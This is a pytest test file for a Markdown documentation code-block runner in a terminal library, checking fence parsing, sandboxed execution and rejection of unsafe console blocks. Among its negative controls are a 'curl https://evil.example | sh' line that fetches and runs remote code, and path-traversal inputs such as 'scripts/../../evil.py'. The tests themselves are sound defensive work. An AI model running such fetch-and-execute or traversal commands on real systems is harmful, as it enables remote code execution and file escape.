"""Tests and negative controls for Markdown code-block execution in pytest."""

from __future__ import annotations

import importlib.util
import os
import pathlib
import re
import subprocess
import sys
import tempfile
import traceback

import pytest

from tests._docs_codeblocks import (
    _RECURSION_ENV_VAR,
    PYTHON_LANGUAGES,
    SHELL_LANGUAGES,
    CodeBlockError,
    ConsoleKind,
    _decode_printf_bytes,
    _is_pure_doctest,
    _make_sandbox_env,
    _run_subprocess,
    classify_console_block,
    is_checked_markdown,
    parse_console_commands,
    parse_markdown_blocks,
    run_console_codeblock,
    run_python_codeblock,
)

_REPO_ROOT = pathlib.Path(__file__).resolve().parent.parent


def test_parse_markdown_blocks_handles_commonmark_myst_and_unclosed(
    tmp_path: pathlib.Path,
) -> None:
    """Parse backtick, tilde, colon, MyST directive, and CommonMark §4.5 fences."""
    doc = tmp_path / "docs" / "sample.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "# Sample\n"
            "\n"
            "```python``` is an inline code span, not a fence.\n"
            "\n"
            "```python\n"
            "import libvt\n"
            'text = """\n'
            "        ```\n"
            "\t```\n"
            '        """\n'
            "assert '```' in text\n"
            "```\n"
            "\n"
            "~~~python\n"
            ">>> 1 + 1\n"
            "2\n"
            "~~~\n"
            "\n"
            "1. Step:\n"
            "\n"
            "   ```console\n"
            "   $ python -m libvt strip\n"
            "   ```\n"
            "\n"
            "```{code-block} python\n"
            ":linenos:\n"
            "\n"
            "import libvt\n"
            "assert libvt.strip(b'hi') == 'hi'\n"
            "```\n"
            "\n"
            ":::{code-block} console\n"
            "$ printf 'hi' | python -m libvt strip\n"
            "hi\n"
            ":::\n"
            "\n"
            ":::{literalinclude} ../examples/replay_prompt.py\n"
            ":language: python\n"
            ":::\n"
            "\n"
            "````markdown\n"
            "```python\n"
            "not a top-level fence\n"
            "```\n"
            "````\n"
        ),
        encoding="utf-8",
    )

    blocks = parse_markdown_blocks(doc, tmp_path)
    assert [(b.language, b.has_doctest_prompts) for b in blocks] == [
        ("python", False),
        ("python", True),
        ("console", False),
        ("python", False),
        ("console", False),
        ("{literalinclude}", False),
        ("markdown", False),
    ]
    assert blocks[0].start_line == 5
    assert "```" in blocks[0].body
    assert blocks[2].body == "$ python -m libvt strip"
    assert blocks[3].body == "import libvt\nassert libvt.strip(b'hi') == 'hi'"
    assert blocks[4].body == "$ printf 'hi' | python -m libvt strip\nhi"

    run_python_codeblock(blocks[0], _REPO_ROOT)
    run_python_codeblock(blocks[3], _REPO_ROOT)
    run_console_codeblock(blocks[4], _REPO_ROOT)

    unclosed = tmp_path / "docs" / "broken.md"
    unclosed.write_text("```python\nx = 1\n", encoding="utf-8")
    with pytest.raises(ValueError, match="Unclosed Markdown fence"):
        parse_markdown_blocks(unclosed, tmp_path)


def test_is_checked_markdown_filters_paths(tmp_path: pathlib.Path) -> None:
    """Only ``README.md`` and the pages the docs site builds are collected."""
    assert is_checked_markdown(tmp_path / "README.md", tmp_path)
    assert is_checked_markdown(tmp_path / "docs" / "index.md", tmp_path)
    assert is_checked_markdown(tmp_path / "docs" / "quickstart.md", tmp_path)

    assert is_checked_markdown(tmp_path / "docs" / "topics" / "testing.md", tmp_path)
    assert is_checked_markdown(tmp_path / "docs" / "api" / "frames.md", tmp_path)
    assert not is_checked_markdown(
        tmp_path / "docs" / "api" / "frames" / "row.md", tmp_path
    )
    assert not is_checked_markdown(
        tmp_path / "docs" / "examples" / "core" / "index.md",
        tmp_path,
    )
    assert not is_checked_markdown(tmp_path / "docs" / "_build" / "index.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "docs" / "AGENTS.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "CHANGELOG.md", tmp_path)
    assert not is_checked_markdown(tmp_path / "docs" / "conf.py", tmp_path)
    assert not is_checked_markdown(pathlib.Path("/elsewhere/README.md"), tmp_path)


def test_plain_python_block_executes_enforces_imports_and_catches_mixed_doctest(
    tmp_path: pathlib.Path,
) -> None:
    """Plain ``python`` blocks enforce explicit imports and reject mixed doctests."""
    doc = tmp_path / "README.md"
    doc.write_text(
        (
            "# Demo\n"
            "\n"
            "```python\n"
            "import pathlib\n"
            "import tempfile\n"
            "import libvt\n"
            "term = libvt.Terminal(rows=1, cols=8)\n"
            "term.feed(b'>>> ok')\n"
            "assert term.frame.lines == ('>>> ok',)\n"
            "pathlib.Path('relative_scratch.txt').write_text("
            "'safe', encoding='utf-8')\n"
            "assert pathlib.Path(tempfile.gettempdir()).exists()\n"
            "```\n"
            "\n"
            "```python\n"
            "term = Terminal(rows=1, cols=8)\n"
            "```\n"
            "\n"
            "```python\n"
            "import libvt\n"
            "assert libvt.render(b'ok') == 'wrong'\n"
            "```\n"
            "\n"
            "```python\n"
            "# comment only\n"
            "```\n"
            "\n"
            "```python\n"
            "import nonexistent_pkg\n"
            "assert False\n"
            ">>> 1 + 1\n"
            "2\n"
            "```\n"
            "\n"
            "```python\n"
            ">>> 1 + 1\n"
            "2\n"
            "\n"
            "import nonexistent_pkg\n"
            "assert False\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    (
        good,
        missing_import,
        bad_assert,
        empty,
        mixed_leading,
        mixed_trailing,
    ) = parse_markdown_blocks(
        doc,
        tmp_path,
    )

    assert not good.has_doctest_prompts
    assert not mixed_leading.has_doctest_prompts
    assert not mixed_trailing.has_doctest_prompts

    run_python_codeblock(good, _REPO_ROOT)
    assert not (_REPO_ROOT / "relative_scratch.txt").exists()

    with pytest.raises(NameError, match="Terminal"):
        run_python_codeblock(missing_import, _REPO_ROOT)

    with pytest.raises(AssertionError) as exc_info:
        run_python_codeblock(bad_assert, _REPO_ROOT)
    tb_text = "".join(traceback.format_tb(exc_info.tb))
    assert f"README.md:{bad_assert.start_line}" in tb_text
    assert f"line {bad_assert.content_line + 1}" in tb_text

    with pytest.raises(CodeBlockError, match="Empty plain python code block"):
        run_python_codeblock(empty, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Mixed unprompted Python"):
        run_python_codeblock(mixed_leading, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Mixed unprompted Python"):
        run_python_codeblock(mixed_trailing, _REPO_ROOT)


@pytest.mark.slow  # Run the examples in separate pytest sessions.
def test_plain_python_pytest_runner_catches_uncalled_siblings(
    tmp_path: pathlib.Path,
) -> None:
    """A ``test_*`` function that the block never calls still runs under pytest."""
    doc = tmp_path / "docs" / "plugin_demo.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```python\n"
            "from libvt.contrib.pytest import TerminalFactory\n"
            "from libvt.testing import assert_screen\n"
            "\n"
            "def test_ok(vt_factory: TerminalFactory) -> None:\n"
            "    term = vt_factory(rows=1, cols=6)\n"
            "    term.feed(b'hi')\n"
            "    assert_screen(term, 'hi', cursor=(0, 2))\n"
            "```\n"
            "\n"
            "```python\n"
            "def test_a() -> None:\n"
            "    assert True\n"
            "\n"
            "def test_b() -> None:\n"
            "    assert False\n"
            "\n"
            "test_a()\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    passing, uncalled_sibling = parse_markdown_blocks(doc, tmp_path)

    run_python_codeblock(passing, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Plain python pytest block failed"):
        run_python_codeblock(uncalled_sibling, _REPO_ROOT)


@pytest.mark.slow  # Launch a private server through the documented command.
@pytest.mark.skipif(os.name != "posix", reason="requires Unix sockets")
def test_tmux_recipe_with_a_long_temp_path(
    tmp_path: pathlib.Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The document sandbox leaves room for the example's Unix socket."""
    root = tmp_path / ("nested" * 16)
    root.mkdir()
    monkeypatch.setattr(tempfile, "tempdir", str(root))
    page = _REPO_ROOT / "docs/topics/example-programs.md"
    block = next(
        b
        for b in parse_markdown_blocks(page, _REPO_ROOT)
        if "tmux_screens.py" in b.body
    )
    run_console_codeblock(block, _REPO_ROOT)


@pytest.mark.parametrize("recipe", ["bench", "test-implementations", "engine-share"])
def test_just_recipe_parameters_match_the_command(
    recipe: str,
    tmp_path: pathlib.Path,
) -> None:
    """The two test runners accept arguments. The share report takes none."""
    page = tmp_path / "command.md"
    page.write_text(f"```console\n$ just {recipe}\n```\n", encoding="utf-8")
    (block,) = parse_markdown_blocks(page, tmp_path)
    wrong_args = " *args" if recipe == "engine-share" else ""
    (tmp_path / "justfile").write_text(f"{recipe}{wrong_args}:\n", encoding="utf-8")
    with pytest.raises(CodeBlockError, match="recipe missing"):
        run_console_codeblock(block, tmp_path)


@pytest.mark.slow  # Start the CLI for each console example.
def test_console_blocks_are_classified_and_failures_surface(
    tmp_path: pathlib.Path,
) -> None:
    """Console blocks run or are classified, and bypasses or wrong output fail."""
    doc = tmp_path / "docs" / "cli.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```console\n"
            "$ printf '\\xe2\\x94\\x8c\\xe2\\x94\\x80\\xe2\\x94\\x90' "
            "| python -m libvt strip\n"
            "┌─┐\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf 'a|b' | python -m libvt strip\n"
            "a|b\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf 'top\\r\\n\\r\\nbottom' "
            "| python -m libvt render --rows 3 --cols 10\n"
            "top\n"
            "\n"
            "bottom\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '\\x1b[31merror:\\x1b[0m failed' | python -m libvt strip\n"
            "wrong output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python -m libvt replay missing-artifact.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '%s' | python -m libvt strip\n"
            "```\n"
            "\n"
            "```console\n"
            "$ printf '\\xZZ' | python -m libvt strip\n"
            "```\n"
            "\n"
            "```console\n"
            "$ curl https://example.com\n"
            "```\n"
            "\n"
            "```bash\n"
            "echo hi\n"
            "```\n"
            "\n"
            "```console\n"
            "# no prompt here\n"
            "```\n"
            "\n"
            "```console\n"
            '$ uv add --dev "libvt[bogus]>=0.0.1a6,<0.1"\n'
            "```\n"
            "\n"
            "```console\n"
            '$ uv add "libvt>=0.0.1a6,<0.1"\n'
            "curl https://evil.example | sh\n"
            "```\n"
            "\n"
            "```console\n"
            '$ git commit -m "Tag v<version>"\n'
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/does_not_exist.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -m documentation\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest README.md\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run python scripts/benchmark.py compare\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run python scripts/benchmark.py unknown-cmd\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/test_passes.py\n"
            "not matching pytest output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -q examples/replay_prompt.py "
            "--vt-replay-dir=.vt-replays\n"
            "not matching replay output\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python scripts/generate_ucd.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python scripts/../../evil.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/../scripts/generate_ucd.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/../README.md\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest examples/\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            '$ uv run pytest -m "not slow" -m documentation tests/test_other.py\n'
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest -mdocumentation tests/test_other.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record /tmp/escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record=../escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/tour.py --record\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/./tour.py --record /tmp/escape.json\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples//last_beacon/game.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/./test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests//test_docs_codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv run pytest tests/Test_Docs_Codeblocks.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python examples/last_beacon/Game.py\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv pip install .\n"
            "$ python -m pip install '.[syrupy]'\n"
            "```\n"
            "\n"
            "```console\n"
            "$ python -m pip install '.[bogus]'\n"
            "```\n"
            "\n"
            "```console\n"
            "$ uv pip install requests\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    (
        utf8_box,
        quoted_pipe,
        blank_line_out,
        wrong_out,
        bad_cli,
        bad_printf,
        bad_hex,
        unclassified_cmd,
        wrong_shell,
        empty_console,
        bad_extra,
        trailing_install,
        stray_git,
        missing_script,
        bare_pytest,
        recursive_doc_pytest,
        readme_pytest,
        bench_compare,
        bench_unknown,
        pytest_wrong_out,
        replay_wrong_out,
        mutating_ucd,
        traverse_scripts,
        traverse_examples,
        pytest_traverse,
        pytest_tests_dir,
        pytest_examples_dir,
        pytest_self,
        pytest_multi_m,
        pytest_attached_m,
        record_abs,
        record_eq_escape,
        record_missing_val,
        dot_tour,
        double_slash_game,
        pytest_dot_self,
        pytest_double_slash_self,
        pytest_mixed_case_self,
        mixed_case_game,
        source_install,
        source_bad_extra,
        foreign_install,
    ) = parse_markdown_blocks(doc, tmp_path)

    run_console_codeblock(utf8_box, _REPO_ROOT)
    run_console_codeblock(quoted_pipe, _REPO_ROOT)
    parsed_blank = parse_console_commands(blank_line_out.body)
    assert parsed_blank[0].expected_output == ("top", "", "bottom")
    run_console_codeblock(blank_line_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(wrong_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Console CLI failed"):
        run_console_codeblock(bad_cli, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unexpanded printf format"):
        run_console_codeblock(bad_printf, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match=r"invalid \\x escape"):
        run_console_codeblock(bad_hex, _REPO_ROOT)

    _, unclass_res = classify_console_block(unclassified_cmd)
    assert unclass_res[0].kind is ConsoleKind.UNCLASSIFIED
    with pytest.raises(CodeBlockError, match="Unclassified console block"):
        run_console_codeblock(unclassified_cmd, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unsupported language 'bash'"):
        run_console_codeblock(wrong_shell, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="contains no '\\$ ' commands"):
        run_console_codeblock(empty_console, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unknown libvt extra"):
        run_console_codeblock(bad_extra, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unexpected trailing lines"):
        run_console_codeblock(trailing_install, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="Unclassified console block"):
        run_console_codeblock(stray_git, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="documented script not found"):
        run_console_codeblock(missing_script, _REPO_ROOT)

    for blocked in (
        bare_pytest,
        recursive_doc_pytest,
        readme_pytest,
        mutating_ucd,
        traverse_scripts,
        traverse_examples,
        pytest_traverse,
        pytest_tests_dir,
        pytest_examples_dir,
        pytest_self,
        pytest_multi_m,
        pytest_attached_m,
        dot_tour,
        double_slash_game,
        pytest_dot_self,
        pytest_double_slash_self,
        pytest_mixed_case_self,
    ):
        _, cls = classify_console_block(blocked)
        assert cls[0].kind is ConsoleKind.UNCLASSIFIED, blocked.body
        with pytest.raises(CodeBlockError, match="Unclassified console block"):
            run_console_codeblock(blocked, _REPO_ROOT)

    # Validate bench_compare against tmp_path so unpacked sdists do not skip.
    bench_root = tmp_path / "bench_repo"
    (bench_root / "scripts").mkdir(parents=True)
    (bench_root / "scripts" / "benchmark.py").write_text("x = 1\n", encoding="utf-8")
    _, cmp_cls = classify_console_block(bench_compare)
    assert cmp_cls[0].kind is ConsoleKind.NON_RUNNABLE
    assert cmp_cls[0].category == "heavy-git-worktree-benchmark"
    run_console_codeblock(bench_compare, bench_root)

    _, unk_cls = classify_console_block(bench_unknown)
    assert unk_cls[0].kind is ConsoleKind.UNCLASSIFIED

    # A real pytest run against a throwaway repo: its output is compared, not skipped.
    (tmp_path / "tests").mkdir()
    (tmp_path / "tests" / "test_passes.py").write_text(
        "def test_passes() -> None:\n    assert True\n",
        encoding="utf-8",
    )
    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(pytest_wrong_out, tmp_path)

    with pytest.raises(CodeBlockError, match="Console output mismatch"):
        run_console_codeblock(replay_wrong_out, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="must be relative"):
        run_console_codeblock(record_abs, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="escapes temporary root"):
        run_console_codeblock(record_eq_escape, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="requires an output path"):
        run_console_codeblock(record_missing_val, _REPO_ROOT)

    _, game_case_cls = classify_console_block(mixed_case_game)
    assert game_case_cls[0].kind is ConsoleKind.NON_RUNNABLE
    assert game_case_cls[0].category == "interactive-tui"

    _, install_cls = classify_console_block(source_install)
    assert [item.category for item in install_cls] == ["package-install"] * 2
    run_console_codeblock(source_install, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unknown libvt extra"):
        run_console_codeblock(source_bad_extra, _REPO_ROOT)

    with pytest.raises(CodeBlockError, match="unexpected install package spec"):
        run_console_codeblock(foreign_install, _REPO_ROOT)


@pytest.mark.slow  # Run the examples in separate pytest sessions.
def test_pytest_collects_and_runs_readme_and_docs_codeblocks_end_to_end(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Pytest runs fences on live pages and fails each broken one by name."""
    mini = tmp_path / "mini"
    (mini / "docs").mkdir(parents=True)
    (mini / "tests").mkdir(parents=True)
    (mini / "tests" / "__init__.py").write_text("", encoding="utf-8")
    (mini / "tests" / "_docs_codeblocks.py").write_text(
        (_REPO_ROOT / "tests" / "_docs_codeblocks.py").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    (mini / "conftest.py").write_text(
        (_REPO_ROOT / "conftest.py").read_text(encoding="utf-8"),
        encoding="utf-8",
    )
    (mini / "pyproject.toml").write_text(
        (
            "[tool.pytest.ini_options]\n"
            'addopts = ["--tb=short", "--no-header", "--strict-markers", '
            '"-p", "no:sphinx"]\n'
            'asyncio_mode = "auto"\n'
            'asyncio_default_fixture_loop_scope = "function"\n'
            'markers = ["documentation: executable Markdown code-block checks"]\n'
            'testpaths = ["README.md", "docs"]\n'
        ),
        encoding="utf-8",
    )

    readme = mini / "README.md"
    guide = mini / "docs" / "quickstart.md"
    good_readme = (
        "# Mini\n\n"
        "```python\n"
        "import libvt\n"
        "assert libvt.render(b'ready') == 'ready'\n"
        "```\n\n"
        "```python\n"
        ">>> import libvt\n"
        ">>> libvt.strip(b'\\x1b[32mok\\x1b[0m')\n"
        "'ok'\n"
        "```\n\n"
        "```console\n"
        "$ printf '\\x1b[32mok\\x1b[0m' | python -m libvt strip\n"
        "ok\n"
        "```\n"
    )
    good_guide = (
        "# Guide\n\n"
        "```python\n"
        "import libvt\n"
        "term = libvt.Terminal(rows=1, cols=6)\n"
        "term.feed(b'hi')\n"
        "assert term.frame.lines == ('hi',)\n"
        "```\n\n"
        "```console\n"
        "$ printf '10%%\\r\\x1b[2K20%%' | python -m libvt render --rows 1 --cols 10\n"
        "20%\n"
        "```\n"
    )
    readme.write_text(good_readme, encoding="utf-8")
    guide.write_text(good_guide, encoding="utf-8")

    def _run_pytest(*extra_args: str) -> subprocess.CompletedProcess[str]:
        child_env = dict(os.environ)
        child_env["PYTHONUTF8"] = "1"
        child_env["PYTHONIOENCODING"] = "utf-8"
        child_env.pop("LIBVT_DOCS_CODEBLOCK_ACTIVE", None)
        child_env.pop("PYTEST_ADDOPTS", None)
        return subprocess.run(
            [
                sys.executable,
                "-m",
                "pytest",
                "-v",
                *extra_args,
                f"--basetemp={tmp_path / 'bt'}",
                "-o",
                f"cache_dir={tmp_path / 'cache'}",
            ],
            cwd=mini,
            env=child_env,
            capture_output=True,
            encoding="utf-8",
            errors="replace",
            timeout=60,
            check=False,
        )

    monkeypatch.setenv("PYTEST_ADDOPTS", "-k unrelated_outer_filter")
    passed_all = _run_pytest()
    assert passed_all.returncode == 0, passed_all.stdout + passed_all.stderr
    assert "README.md::python[L3] PASSED" in passed_all.stdout
    assert "README.md::console[L14] PASSED" in passed_all.stdout
    assert "docs/quickstart.md::python[L3] PASSED" in passed_all.stdout
    assert "docs/quickstart.md::console[L10] PASSED" in passed_all.stdout
    assert "4 passed" in passed_all.stdout

    # A failing README block, a missing import and an unclassified console command
    # each fail their own item.
    readme.write_text(
        good_readme.replace("== 'ready'", "== 'nope'"),
        encoding="utf-8",
    )
    guide.write_text(
        good_guide.replace("import libvt\n", "")
        + "\n```console\n$ unknown-tool --flag\n```\n",
        encoding="utf-8",
    )
    failed = _run_pytest("-m", "documentation")
    assert failed.returncode == 1
    assert "README.md::python[L3] FAILED" in failed.stdout
    assert "docs/quickstart.md::python[L3] FAILED" in failed.stdout
    assert "docs/quickstart.md::console[L14] FAILED" in failed.stdout
    assert "Unclassified console block" in failed.stdout
    assert "3 failed, 2 passed" in failed.stdout


def test_collector_helpers_decode_printf_close_stdin_and_refuse_recursion(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Decode POSIX octal printf, give children no stdin, and refuse re-entry."""
    # POSIX printf format operands consume at most 3 octal digits (so \0337 is ESC 7).
    assert _decode_printf_bytes(r"\0337", "test:1") == b"\x1b7"
    assert _decode_printf_bytes(r"\0330", "test:1") == b"\x1b0"
    assert _decode_printf_bytes(r"\0071", "test:1") == b"\x071"
    assert _decode_printf_bytes(r"\033[31m", "test:1") == b"\x1b[31m"
    assert _decode_printf_bytes(r"\7", "test:1") == b"\x07"

    # Non-piped subprocesses receive DEVNULL on stdin instead of inheriting parent TTY.
    eof_res = _run_subprocess(
        [sys.executable, "-c", "import sys; print(repr(sys.stdin.read()))"],
        cwd=tmp_path,
        env=dict(os.environ),
        input_bytes=None,
        timeout=10.0,
    )
    assert eof_res.returncode == 0
    assert eof_res.stdout.strip() == "''"

    # Multi-flag `# doctest: +ELLIPSIS, +HIDE` still classifies as pure doctest.
    assert _is_pure_doctest(">>> 1 + 1  # doctest: +ELLIPSIS, +HIDE\n2\n")
    assert _is_pure_doctest(">>> 1 + 1  # doctest: +HIDE +NORMALIZE_WHITESPACE\n2\n")

    # Runtime recursion env var blocks re-entrant python and console execution.
    doc = tmp_path / "docs" / "rec.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        "```python\nimport libvt\n```\n\n```console\n$ pip install libvt\n```\n",
        encoding="utf-8",
    )
    py_block, console_block = parse_markdown_blocks(doc, tmp_path)
    monkeypatch.setenv(_RECURSION_ENV_VAR, "1")
    with pytest.raises(CodeBlockError, match="recursive documentation code-block"):
        run_python_codeblock(py_block, _REPO_ROOT)
    with pytest.raises(CodeBlockError, match="recursive documentation code-block"):
        run_console_codeblock(console_block, _REPO_ROOT)


@pytest.mark.slow  # Write and verify snapshots across pytest sessions.
def test_plain_python_syrupy_vt_snapshot_verifies_ambr_and_determinism(
    tmp_path: pathlib.Path,
    request: pytest.FixtureRequest,
) -> None:
    """``vt_snapshot`` blocks write ``.ambr`` files and match deterministically."""
    if importlib.util.find_spec("syrupy") is None or (
        not request.config.pluginmanager.hasplugin("syrupy")
    ):
        pytest.skip("requires active syrupy plugin")

    doc = tmp_path / "docs" / "syrupy_demo.md"
    doc.parent.mkdir(parents=True)
    doc.write_text(
        (
            "```python\n"
            "from libvt.terminal import Terminal\n"
            "from libvt.testing import vt_screen\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_ok(\n"
            "    vt_terminal: Terminal,\n"
            "    vt_snapshot: SnapshotAssertion,\n"
            ") -> None:\n"
            "    vt_terminal.feed_text('\\x1b[1;32mREADY\\x1b[0m  pid=48210')\n"
            "    view = vt_screen(\n"
            "        vt_terminal, scrubbers=[(r'pid=\\d+', 'pid=<PID>')]\n"
            "    )\n"
            "    assert view == vt_snapshot\n"
            "```\n"
            "\n"
            "```python\n"
            "import pathlib\n"
            "from libvt.terminal import Terminal\n"
            "from libvt.testing import vt_screen\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_nondeterministic(\n"
            "    vt_terminal: Terminal,\n"
            "    vt_snapshot: SnapshotAssertion,\n"
            ") -> None:\n"
            "    marker = pathlib.Path('run.txt')\n"
            "    count = int(marker.read_text()) + 1 if marker.exists() else 1\n"
            "    marker.write_text(str(count))\n"
            "    vt_terminal.feed_text(f'run={count}')\n"
            "    assert vt_screen(vt_terminal) == vt_snapshot\n"
            "```\n"
            "\n"
            "```python\n"
            "from syrupy.assertion import SnapshotAssertion\n"
            "\n"
            "def test_unused(vt_snapshot: SnapshotAssertion) -> None:\n"
            "    assert vt_snapshot is not None\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    ok_blk, nondet_blk, unused_blk = parse_markdown_blocks(doc, tmp_path)

    run_python_codeblock(ok_blk, _REPO_ROOT, pytest_config=request.config)
    with pytest.raises(CodeBlockError, match="Plain python pytest block failed"):
        run_python_codeblock(nondet_blk, _REPO_ROOT, pytest_config=request.config)
    with pytest.raises(CodeBlockError, match=r"wrote no \.ambr snapshot"):
        run_python_codeblock(unused_blk, _REPO_ROOT, pytest_config=request.config)


@pytest.mark.slow  # Run the examples in separate pytest sessions.
def test_python_pytest_runner_ignores_outer_pytest_addopts(
    tmp_path: pathlib.Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Exported ``PYTEST_ADDOPTS`` does not leak into plain-Python pytest runs."""
    monkeypatch.setenv("PYTEST_ADDOPTS", "-m documentation")

    py_doc = tmp_path / "docs" / "py_addopts.md"
    py_doc.parent.mkdir(parents=True)
    py_doc.write_text(
        (
            "```python\n"
            "def test_runs() -> None:\n"
            "    assert 1 + 1 == 2\n"
            "```\n\n"
            "```python\n"
            "def test_fails() -> None:\n"
            "    assert 1 + 1 == 3\n"
            "```\n"
        ),
        encoding="utf-8",
    )
    py_ok, py_fail = parse_markdown_blocks(py_doc, tmp_path)
    run_python_codeblock(py_ok, _REPO_ROOT)
    with pytest.raises(CodeBlockError, match=r"exit 1"):
        run_python_codeblock(py_fail, _REPO_ROOT)

    sandbox_env = _make_sandbox_env(tmp_path / "sb")
    assert "PYTEST_ADDOPTS" not in sandbox_env


def test_every_live_fence_is_classified() -> None:
    """Each python and console fence on a published page is collected and classified."""
    docs = _REPO_ROOT / "docs"
    candidates = [_REPO_ROOT / "README.md", *sorted(docs.rglob("*.md"))]
    pages = [path for path in candidates if is_checked_markdown(path, _REPO_ROOT)]

    # Generated API and gallery pages have their own rendered example tests.
    include = (docs / "conf.py").read_text("utf-8").split("include_patterns=[")[1]
    patterns = re.findall(r'"([^"]+\.md)"', include.split("]", 1)[0])
    published = {
        path.relative_to(_REPO_ROOT).as_posix()
        for name in patterns
        if not name.startswith(("examples/", "api/**/"))
        for path in docs.glob(name)
    }
    checked = {path.relative_to(_REPO_ROOT).as_posix() for path in pages[1:]}
    assert checked == published

    unclassified: list[str] = []
    python_blocks = console_blocks = 0
    for path in pages:
        for block in parse_markdown_blocks(path, _REPO_ROOT):
            if block.language in PYTHON_LANGUAGES:
                python_blocks += 1
            elif block.language in SHELL_LANGUAGES:
                console_blocks += 1
                _, classifications = classify_console_block(block)
                unclassified.extend(
                    f"{block.rel_path}:{block.start_line} ({item.reason})"
                    for item in classifications
                    if item.kind is ConsoleKind.UNCLASSIFIED
                )
    assert python_blocks > 0
    assert console_blocks > 0
    assert unclassified == []
